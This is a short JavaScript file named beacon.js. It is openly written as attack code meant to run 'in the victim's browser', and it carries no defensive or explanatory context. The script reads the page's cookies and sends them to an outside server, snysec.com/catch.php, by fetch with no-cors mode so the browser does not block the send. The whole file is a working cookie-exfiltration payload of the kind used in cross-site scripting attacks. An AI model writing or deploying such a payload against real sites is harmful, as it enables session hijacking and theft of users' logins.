// beacon.js
// This script runs in the victim's browser
(async () => {
    const data = document.cookie;
    // Send data to YOUR Apache server
    await fetch('https://snysec.com/catch.php?c=' + encodeURIComponent(data), {
        mode: 'no-cors' // Important: Prevents CORS errors from blocking the send
    });
})();   
